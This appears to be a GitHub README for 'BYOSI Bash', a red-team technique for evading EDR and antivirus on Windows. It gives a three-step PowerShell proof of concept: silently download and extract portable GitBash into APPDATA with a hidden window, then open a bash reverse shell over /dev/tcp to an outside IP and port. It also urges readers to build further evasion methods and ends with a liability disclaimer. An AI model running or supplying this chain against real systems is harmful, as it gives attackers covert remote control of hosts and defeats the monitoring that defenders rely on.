# BYOSI Bash
### Brought to you by:
#### https://github.com/oldkingcone/BYOSI
### &&
#### https://github.com/MalwareSupportGroup/PolyDrop

## Diatribe 
#### The Bring-Your-Own-Script-Interpreter (BYOSI) technique has been a godsend with EDR efficacy testing! It's caught several EDR venders with their pants down, not simply for lack of agent tuning, but rather from the inability to determine what is and is NOT malicious code. The EDR understands heuristics, and when coupled with AI, can give their customers true insight into malicious activity. However, it misses a very key detail that makes malware malicious in the first place... the source code.

#### BYOSI works so well because AV and EDR software only sees what it knows to look for: binary applications with malicious signatures and/or that produce known bad behavior. This is the key weakness. It cannot determine if a program is truly malicious or not until execution, which by then could be far too late. The BYOSI technique enables the user to choose from a known set of portable interpretive languages, then generate a corresponding reverse shell payload. The PolyDrop tool does just that using 13 different scripting languages, except one... BASH

#### That's right, Bash for Windows! Based on GitBash's portable "Thumbdrive edition", anyone can download the portable suite to any Windows system and use it to get remote shell access. It's actually really silly!

#### The PowerShell proof of concept code below demonstrates how simple the attack really is.

1) First, we download the portable GitBash suite from their Github repository. Note the file downloaded is a 7zip auto-extractor application. 

<pre>
C:\Windows\System32\curl.exe --insecure -s -S -g -L -o $env:APPDATA\PortableGit-2.54.0-64-bit.7z.exe "https://github.com/git-for-windows/git/releases/download/v2.54.0.windows.1/PortableGit-2.54.0-64-bit.7z.exe"
</pre>

2) Then, we execute the 7zip auto-extractor using specific arguments passed to the built-in 7zip application to extract the contents silently without user interaction.

<pre>
Start-Process -FilePath $env:APPDATA\PortableGit-2.54.0-64-bit.7z.exe -ArgumentList "-y", "-q", "-o$env:APPDATA\PortableGit" -WindowStyle Hidden -Wait -RedirectStandardOutput $outLog -RedirectStandardError $errLog
</pre>

3) Finally, we execute our reverse shell using raw Bash syntax.

<pre>
& $env:APPDATA\PortableGit\bin\bash.exe -c 'bash -i >& /dev/tcp/192.168.1.3/31337 0>&1'
</pre>

#### The best part about using Bash, like WSL, is contained within its own environment. Meaning any commands executed inside the Bash application remain completely unseen by AV and EDR. No telemetry! Once inside the Bash.exe application, you have access to the same equivalent commands as you'd find in a typical Linux environment, just with an “.exe" file extension. (E.g., `ls.exe`, `chmod.exe`, `cat.exe`, etc.) None of these commands are seen by the EDR because there's no telemetry captured from the Bash.exe application. There's almost always PowerShell telemetry being gathered and alerted on by the EDR, so keep that in mind when using this technique. 

#### We encrourage the reader to come up with other techniques using Bash.exe for Windows. The fact we can install Kali-Linux in WSL and generate payloads all day without Windows Defender having a fit, should be a good indicator of just how much you could get away with using Bash.exe. Anyhow, here's our disclaimer.

## Disclaimer

#### We as the maintainers, are in no way responsible for the misuse or abuse of this repository or the techniques described herein. As a continuation of existing research on the matter, this repository was published for legitimate penetration testing/red teaming purposes, and for educational value. We implore all users of this technique to know the applicable laws in your country of residence before using this repository or technique. 

